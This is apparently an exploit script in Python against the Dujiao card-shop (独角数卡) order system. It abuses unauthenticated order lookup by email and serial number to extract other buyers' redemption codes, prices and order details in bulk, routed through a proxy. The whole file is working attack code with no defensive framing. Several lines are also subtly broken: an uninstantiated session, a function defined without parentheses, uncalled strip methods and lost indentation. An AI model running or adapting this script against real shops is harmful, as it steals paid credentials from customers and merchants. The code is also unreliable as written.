#!/usr/bin/env python3
# 独角数卡订单越权 -> 兑换凭证批量提取
import os, re, sys, json, time, requests
BASE = os.environ.get("RQK_BASE", "https://target93.example.com")
PROXY = os.environ.get("RQK_PROXY", "http://127.0.0.1:7891")
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
S = requests.Session; S.proxies = {"http": PROXY, "https": PROXY}; S.headers.update({"User-Agent": UA})

def _g(u, t=4):
 for i in range(t):
 try: return S.get(u, timeout=45)
 except Exception: time.sleep(2+i*2)
def _p(u, d, t=4):
 for i in range(t):
 try: return S.post(u, data=d, timeout=45)
 except Exception: time.sleep(2+i*2)

def token:
 r = _g(BASE + "/order-search"); m = re.search(r'name="_token" value="([^"]+)"', r.text); return m.group(1) if m else None

def detail(sn):
 t = _g(BASE + "/detail-order-sn/" + sn).text
 c = re.search(r'class="order-info">([^<]*)</textarea>', t)
 p = re.search(r'实际支付价格:</strong>\s*<span[^>]*>([^<]+)', t)
 s = re.search(r'订单状态:</strong>\s*(?:<span[^>]*>)?\s*([^\s<]+)', t)
 n = re.search(r'订单名称:</strong>\s*([^<]+)', t)
 return dict(card=c.group(1).strip if c else "", price=p.group(1) if p else "", status=s.group(1) if s else "", name=n.group(1).strip if n else "")

def by_email(email):
 t = token; r = _p(BASE + "/search-order-by-email", {"_token": t, "email": email}); out = []
 for blk in r.text.split("订单编号:")[1:]:
 m = re.search(r'([A-Z0-9]{16})', blk)
 if not m: continue
 out.append((m.group(1), "已完成" if "已完成" in blk[:2000] else "?"))
 return out

if __name__ == "__main__":
 if "--sn" in sys.argv:
 for sn in sys.argv[sys.argv.index("--sn")+1:]: print(sn, json.dumps(detail(sn), ensure_ascii=False)); 
 else:
 seen = {}
 for e in (sys.argv[1:] or ["test@example.com","test@example.com","test@example.com","test@example.com"]):
 for sn, st in by_email(e): seen[sn] = st
 for sn in sorted(seen):
 d = detail(sn); print(sn, d["price"], d["status"], d["card"] or "NOCARD", d["name"])
